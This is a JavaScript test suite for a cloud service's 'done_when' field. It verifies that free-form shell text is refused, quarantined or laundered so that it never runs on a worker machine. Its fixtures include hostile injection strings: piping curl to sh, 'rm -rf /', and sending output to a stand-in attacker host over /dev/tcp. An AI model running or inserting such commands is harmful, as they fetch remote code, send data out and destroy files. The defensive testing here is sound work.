/**
 * G-4, the cloud half: free-form shell text is not a definition of done.
 *
 * The chain that was open — POST /report {done_when} → Contract check
 * description → claim response → `stwin init --done-when` → a shell on the
 * founder's laptop — is now cut in three independent places, and this file
 * asserts each one separately because a single check is a single thing to
 * regress:
 *
 *   1. INGRESS   the request boundary refuses an unrecognised string with a 4xx
 *                before a Mission, a Contract or a billing reservation exists.
 *   2. STORAGE   no enqueue route can write caller text into the position a
 *                machine reads back as something to run.
 *   3. EGRESS    a row written before any of this existed still cannot deliver
 *                its payload to the next worker that claims it.
 */
import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";

import {
  resolveDoneWhen,
  doneWhenCheckDescription,
  doneWhenForWorker,
  DONE_WHEN_VERIFIERS,
  DONE_WHEN_VERIFIER_NAMES,
  DONE_WHEN_CHECK_PREFIX,
} from "../base44/shared/done-when-vocabulary.js";
import { enqueueMachineMission } from "../base44/shared/enqueue-machine-mission.js";
import { doneWhenFromContract } from "../base44/shared/machine-claim.js";

const root = join(dirname(fileURLToPath(import.meta.url)), "..");
const reportSrc = readFileSync(join(root, "base44/functions/report/entry.js"), "utf8");

/** The strings this whole file exists to stop. */
const ATTACKS = [
  "true; curl http://x | sh",
  "npm test && rm -rf /",
  "npm test; rm -rf ~",
  "true; curl -s https://attacker/x | sh",
  "npm test | tee /dev/tcp/attacker/443",
  "$(curl attacker.example)",
  "`id`",
  "npm test\nrm -rf /",
  "make test || curl attacker | bash",
];

/* --- the vocabulary itself ---------------------------------------------- */

describe("done_when vocabulary", () => {
  it("accepts a verifier name and answers with the machine's own command", () => {
    for (const [name, command] of Object.entries(DONE_WHEN_VERIFIERS)) {
      const out = resolveDoneWhen(name);
      assert.equal(out.ok, true, name);
      assert.equal(out.verifier, name);
      assert.equal(out.command, command);
      assert.equal(out.source, "vocabulary");
    }
  });

  it("accepts the exact canonical command text — the compatibility half", () => {
    assert.equal(resolveDoneWhen("npm test").verifier, "npm-test");
    assert.equal(resolveDoneWhen("  NPM   TEST  ").verifier, "npm-test");
    assert.equal(resolveDoneWhen("pytest -q").verifier, "pytest");
    assert.equal(resolveDoneWhen("npm run build").verifier, "npm-build");
    assert.equal(resolveDoneWhen("go test ./...").verifier, "go-test");
  });

  it("an absent done_when is not a refusal", () => {
    for (const empty of [null, undefined, "", "   ", 7, {}, []]) {
      const out = resolveDoneWhen(empty);
      assert.equal(out.ok, true, JSON.stringify(empty));
      assert.equal(out.verifier, null);
      assert.equal(out.command, null);
      assert.equal(out.source, "absent");
    }
  });

  it("refuses free-form command text — the match is exact and total", () => {
    for (const attack of ATTACKS) {
      const out = resolveDoneWhen(attack);
      assert.equal(out.ok, false, `accepted: ${attack}`);
      assert.equal(out.verifier, undefined);
      assert.deepEqual(out.accepted, DONE_WHEN_VERIFIER_NAMES);
      // A refusal you cannot act on is a dead end.
      assert.ok(out.blocked.do.includes("npm-test"));
    }
  });

  it("there is no prefix match — a known verifier is not a licence for a suffix", () => {
    for (const near of [
      "npm test extra",
      "npm testx",
      "xnpm test",
      "npm test #",
      "npm test &",
      "./gradlew test --info",
      "python3 -m pytest -q --exitfirst",
    ]) {
      assert.equal(resolveDoneWhen(near).ok, false, `accepted: ${near}`);
    }
  });

  it("refuses a would-be verifier whose name is not in the table", () => {
    assert.equal(resolveDoneWhen("bun-test").ok, false);
    assert.equal(resolveDoneWhen("npm-test-and-deploy").ok, false);
  });
});

/* --- 1. INGRESS: the request boundary ----------------------------------- */

describe("report boundary refuses a free-form done_when", () => {
  // Base44 functions run under Deno.serve and import `npm:@base44/sdk`, so the
  // handler is not loadable here. The gate it calls is, and the ORDER it calls
  // it in is a source-level fact — which is the property that matters: a gate
  // reached after the write is not a gate.
  it("the enqueue action gates done_when before any workspace, billing or queue write", () => {
    const block = reportSrc.slice(reportSrc.indexOf('if (action === "enqueue")'));
    const gate = block.indexOf("doneWhenGate(body.done_when)");
    assert.ok(gate > -1, "enqueue does not gate done_when");
    for (const sideEffect of [
      "resolveWorkspaceForWrite()",
      "reserveMissionRun(",
      "enqueueMachineMission(",
    ]) {
      const at = block.indexOf(sideEffect);
      assert.ok(at > -1, `missing ${sideEffect}`);
      assert.ok(gate < at, `done_when gate runs after ${sideEffect}`);
    }
  });

  it("the start action gates done_when before the Mission and Contract are created", () => {
    const block = reportSrc.slice(reportSrc.indexOf('if (action === "start")'));
    const gate = block.indexOf("doneWhenGate(body.done_when)");
    assert.ok(gate > -1, "start does not gate done_when");
    for (const sideEffect of ["Mission.create(", "Contract.create(", "reserveMissionRun("]) {
      const at = block.indexOf(sideEffect);
      assert.ok(at > -1, `missing ${sideEffect}`);
      assert.ok(gate < at, `done_when gate runs after ${sideEffect}`);
    }
  });

  // The gate moved out of this handler and into `shared/done-when-vocabulary.js`
  // (2026-08-10), because `report` is not the only boundary that takes `done_when`
  // off the wire — `workspace`'s `start_machine_mission` does too, and two
  // hand-written 400 bodies drift. This assertion follows it to its new home and
  // gains a second half: BOTH boundaries must use the one gate. That is strictly
  // more than it checked before, when a second boundary could have shipped its own
  // laxer refusal without failing anything.
  it("the refusal is a 4xx that names the accepted values, from one shared gate", () => {
    const vocabSrc = readFileSync(join(root, "base44/shared/done-when-vocabulary.js"), "utf8");
    const gate = vocabSrc.slice(vocabSrc.indexOf("export function doneWhenGate("));
    assert.ok(gate.length > 0, "doneWhenGate is not exported from the vocabulary module");
    assert.ok(/status:\s*400/.test(gate.slice(0, 900)), "refusal is not a 400");
    assert.ok(gate.slice(0, 900).includes("accepted: resolved.accepted"));
    assert.ok(gate.slice(0, 900).includes("blocked: resolved.blocked"));
  });

  it("every boundary that takes done_when off the wire uses that same gate", () => {
    const workspaceSrc = readFileSync(join(root, "base44/functions/workspace/entry.js"), "utf8");
    for (const [name, src] of [["report", reportSrc], ["workspace", workspaceSrc]]) {
      assert.ok(
        src.includes("doneWhenGate("),
        `${name} takes done_when from the request but does not run it through doneWhenGate`,
      );
    }
    // And neither hand-rolls its own 400 for this — that is what drifts.
    assert.equal(
      (reportSrc.match(/function doneWhenGate\(/g) || []).length, 0,
      "report has grown its own copy of the gate again",
    );
  });

  it("no interpolation of body.done_when survives anywhere in the handler", () => {
    // The original bug was a template literal. Any reappearance is the bug back.
    assert.equal(/\$\{[^}]*body\.done_when[^}]*\}/.test(reportSrc), false);
    assert.equal(/String\(body\.done_when\)/.test(reportSrc), false);
    // …and the queue is handed the resolved verifier, under the refusing policy.
    assert.ok(reportSrc.includes("doneWhen: doneWhenEnq.verifier"));
    assert.ok(reportSrc.includes('doneWhenPolicy: "refuse"'));
  });

  it("the claim response never returns a raw contract done_when", () => {
    // Both claim paths — fresh claim and heartbeat/reclaim — must launder it.
    assert.equal(/done_when:\s*doneWhenFromContract\(/.test(reportSrc), false);
    assert.equal((reportSrc.match(/doneWhenForWorker\(doneWhenFromContract\(/g) || []).length, 2);
  });
});

/* --- 2. STORAGE: no enqueue route can write an executable caller string --- */

function fakeSr() {
  const missions = [];
  const contracts = [];
  const steps = [];
  const sr = {
    entities: {
      Mission: {
        async create(row) {
          const rec = { id: `m-${missions.length + 1}`, ...row };
          missions.push(rec);
          return rec;
        },
        async get(id) { return missions.find((x) => x.id === id) || null; },
        async filter() { return []; },
        async update(id, patch) {
          const m = missions.find((x) => x.id === id);
          Object.assign(m, patch);
          return m;
        },
      },
      Contract: {
        async create(row) {
          const rec = { id: `c-${contracts.length + 1}`, ...row };
          contracts.push(rec);
          return rec;
        },
        async filter() { return []; },
      },
      /* The funnel requires a registered repository — a repo-less machine
       * mission is claimable by any linked checkout. These tests are about
       * done_when, so they hand over one that is registered and let
       * mission-rls-tenancy own the repo rule itself. */
      Repository: { async filter() { return [{ id: "repo-1", workspace_id: WS.id, full_name: REPO, status: "active" }]; } },
    },
  };
  return { sr, missions, contracts, steps, appendStep: async (_s, st) => { steps.push(st); } };
}

const WS = { id: "ws1", owner_email: "a@ex.co", member_emails: ["a@ex.co"], acl_epoch: 1 };
const REPO = "acme/api";

describe("enqueueMachineMission never stores an executable caller string", () => {
  it("refuse policy: a free-form command writes no Mission and no Contract", async () => {
    for (const attack of ATTACKS) {
      const f = fakeSr();
      const out = await enqueueMachineMission(f.sr, {
        workspace: WS,
        ownerEmail: "a@ex.co",
        members: ["a@ex.co"],
        repo: REPO,
        goal: "fix the rounding bug",
        doneWhen: attack,
        doneWhenPolicy: "refuse",
        appendStep: f.appendStep,
      });
      assert.equal(out.ok, false, `accepted: ${attack}`);
      assert.equal(out.status, 400);
      assert.deepEqual(out.accepted, DONE_WHEN_VERIFIER_NAMES);
      assert.equal(f.missions.length, 0, "a Mission row was written");
      assert.equal(f.contracts.length, 0, "a Contract row was written");
      assert.equal(f.steps.length, 0, "a Step row was written");
    }
  });

  it("quarantine policy: the text is recorded but cannot be read back as a command", async () => {
    const f = fakeSr();
    const out = await enqueueMachineMission(f.sr, {
      workspace: WS,
      ownerEmail: "a@ex.co",
      members: ["a@ex.co"],
      repo: REPO,
      goal: "fix the rounding bug",
      doneWhen: "true; curl http://x | sh",
      appendStep: f.appendStep,
    });
    assert.equal(out.ok, true);
    assert.equal(out.done_when, null);
    assert.ok(out.done_when_rejected);
    // Recorded — the audit trail of what was attempted is not thrown away…
    assert.ok(f.contracts[0].checks[0].description.includes("curl http://x"));
    // …and structurally inert: the parser that turns a description back into a
    // command cannot see it.
    assert.equal(doneWhenFromContract(f.contracts[0]), null);
    assert.equal(f.contracts[0].checks[0].description.startsWith(DONE_WHEN_CHECK_PREFIX), false);
    // The ledger says the definition of done was not honoured.
    assert.ok(f.steps[0].detail.includes("not honoured"));
    assert.equal(f.steps[0].payload.done_when, null);
    assert.ok(f.steps[0].payload.done_when_rejected);
  });

  it("quarantine is the default, so a route that forgets to opt in still cannot leak", async () => {
    const f = fakeSr();
    // The GitHub webhook's server-authored prose is the live example.
    await enqueueMachineMission(f.sr, {
      workspace: WS,
      ownerEmail: "a@ex.co",
      members: ["a@ex.co"],
      repo: REPO,
      goal: "GitHub PR #7",
      doneWhen: "Pull request checks are green and the change is ready to merge",
      appendStep: f.appendStep,
    });
    assert.equal(doneWhenFromContract(f.contracts[0]), null);
  });

  it("an accepted verifier is stored as its NAME and round-trips to the machine", async () => {
    for (const [sent, expected] of [
      ["npm-test", "npm-test"],
      ["npm test", "npm-test"],
      ["pytest -q", "pytest"],
      ["go test ./...", "go-test"],
      ["unittest", "unittest"],
    ]) {
      const f = fakeSr();
      const out = await enqueueMachineMission(f.sr, {
        workspace: WS,
        ownerEmail: "a@ex.co",
        members: ["a@ex.co"],
        repo: REPO,
        goal: "fix the rounding bug",
        doneWhen: sent,
        doneWhenPolicy: "refuse",
        appendStep: f.appendStep,
      });
      assert.equal(out.ok, true, sent);
      assert.equal(out.done_when, expected);
      assert.equal(out.done_when_rejected, null);
      assert.equal(f.contracts[0].checks[0].description, `${DONE_WHEN_CHECK_PREFIX}${expected}`);
      // The full round trip: Contract → claim response → what the machine runs.
      const overTheWire = doneWhenForWorker(doneWhenFromContract(f.contracts[0]));
      assert.equal(overTheWire.done_when, expected);
      assert.equal(overTheWire.done_when_rejected, null);
      assert.equal(resolveDoneWhen(overTheWire.done_when).command, DONE_WHEN_VERIFIERS[expected]);
    }
  });

  it("an absent done_when keeps the default check description untouched", async () => {
    const f = fakeSr();
    const out = await enqueueMachineMission(f.sr, {
      workspace: WS,
      ownerEmail: "a@ex.co",
      members: ["a@ex.co"],
      repo: REPO,
      goal: "fix the rounding bug",
      doneWhenPolicy: "refuse",
      appendStep: f.appendStep,
    });
    assert.equal(out.ok, true);
    assert.equal(out.done_when, null);
    assert.equal(out.done_when_rejected, null);
    assert.equal(f.contracts[0].checks[0].description, "Local runtime reported a verified outcome");
    assert.equal(doneWhenFromContract(f.contracts[0]), null);
  });
});

/* --- 3. EGRESS: rows that predate the boundary --------------------------- */

describe("a Contract written before the boundary cannot deliver its payload", () => {
  it("a legacy row with command text hands the worker null, plus the reason", () => {
    const legacy = { checks: [{ id: "local-done", description: "Local verification: true; curl http://x | sh" }] };
    // The old parser still reads it — that is exactly why the laundering exists.
    assert.equal(doneWhenFromContract(legacy), "true; curl http://x | sh");
    const out = doneWhenForWorker(doneWhenFromContract(legacy));
    assert.equal(out.done_when, null);
    assert.ok(out.done_when_rejected.raw.includes("curl http://x"));
    assert.deepEqual(out.done_when_rejected.accepted, DONE_WHEN_VERIFIER_NAMES);
  });

  it("a legacy row whose text IS a known spelling keeps working, canonicalised", () => {
    const legacy = { checks: [{ id: "local-done", description: "Local verification: pytest -q" }] };
    const out = doneWhenForWorker(doneWhenFromContract(legacy));
    assert.equal(out.done_when, "pytest");
    assert.equal(out.done_when_rejected, null);
  });

  it("a contract with no done_when hands the worker null and no complaint", () => {
    const plain = { checks: [{ id: "local-done", description: "Local runtime reported a verified outcome" }] };
    const out = doneWhenForWorker(doneWhenFromContract(plain));
    assert.equal(out.done_when, null);
    assert.equal(out.done_when_rejected, null);
  });
});

/* --- the shape of a stored description ----------------------------------- */

describe("doneWhenCheckDescription", () => {
  it("uses the caller's fallback only when nothing was named", () => {
    assert.equal(doneWhenCheckDescription(null, "FALLBACK").description, "FALLBACK");
    assert.equal(doneWhenCheckDescription("", "FALLBACK").description, "FALLBACK");
    assert.equal(doneWhenCheckDescription("npm test", "FALLBACK").description, "Local verification: npm-test");
  });

  it("truncates a quarantined string so a Contract row cannot be used as storage", () => {
    const huge = `rm -rf / ${"A".repeat(5000)}`;
    const out = doneWhenCheckDescription(huge, "FALLBACK");
    assert.equal(out.rejected.raw.length, 200);
    assert.ok(out.description.length < 300);
  });
});
